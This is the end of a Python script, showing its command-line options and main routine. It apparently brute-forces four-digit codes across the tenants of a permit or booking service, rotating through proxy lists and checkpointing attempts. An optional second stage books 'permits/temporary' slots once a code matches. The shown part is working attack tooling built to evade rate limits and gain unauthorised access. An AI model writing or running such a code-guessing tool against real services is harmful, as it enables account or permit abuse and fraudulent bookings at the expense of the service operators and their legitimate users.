    parser.add_argument("--timeout", type=float, default=DEFAULTS["timeout"])
    parser.add_argument("--verbose", action="store_true", help="dump every response in full")
    parser.add_argument("--fresh", action="store_true",
                        help="ignore the checkpoint and re-check all codes")
    parser.add_argument("--no-proxy", action="store_true",
                        help="use the direct connection only")
    parser.add_argument("--stop-on-match", action="store_true",
                        help="halt the whole run after the first MATCH "
                             "(default: scan every target, record each match)")
    parser.add_argument("--no-stage-2", action="store_true",
                        help="stop at stage 1: a 200+token response is the final verdict; "
                             "never call permits/temporary, so no slots get booked")
    parser.add_argument("--proxy-file",
                        help="load proxies from a file (one http://ip:port per line); "
                             "a sibling .json with exit_ip data is used when present")
    parser.add_argument("--targets",
                        help="comma-separated tenant keys (e.g. 384TRANSPORT); "
                             "defaults to the full TARGETS list. Keys not in TARGETS "
                             "are accepted and used as-is")
    parser.add_argument("--checkpoint",
                        help="path to the attempts jsonl (default: attempts.jsonl); "
                             "use a separate file for validation runs")
    return parser.parse_args()


if __name__ == "__main__":
    args = parse_args()
    if args.checkpoint:
        ATTEMPTS_LOG = args.checkpoint
        if FINAL_RESULTS == "final_results.json":
            FINAL_RESULTS = os.path.splitext(ATTEMPTS_LOG)[0] + "_results.json"
    if args.targets:
        by_key = {t["tenant"]: t for t in TARGETS}
        targets = []
        for key in (k.strip() for k in args.targets.split(",")):
            if not key:
                continue
            targets.append(by_key.get(key, {"name": key, "tenant": key}))
        if not targets:
            sys.exit(f"--targets {args.targets!r} listed no tenants")
        unknown = [t["tenant"] for t in targets if t["tenant"] not in by_key]
        if unknown:
            print(f"Warning: {', '.join(unknown)} not in TARGETS; using as-is.")
    else:
        targets = TARGETS
    if args.no_proxy:
        PROXY_LIST.clear()
    elif args.proxy_file:
        load_proxy_file(args.proxy_file)
        if not PROXY_LIST:
            sys.exit(f"--proxy-file {args.proxy_file} contained no proxies")
        print(f"Loaded {len(PROXY_LIST)} proxies from {args.proxy_file}")
    if args.end < args.start:
        sys.exit("--end must be >= --start")
    codes = [f"{i:04d}" for i in range(args.start, args.end + 1)]
    run_probe_sweep(targets=targets, codes=codes, args=args)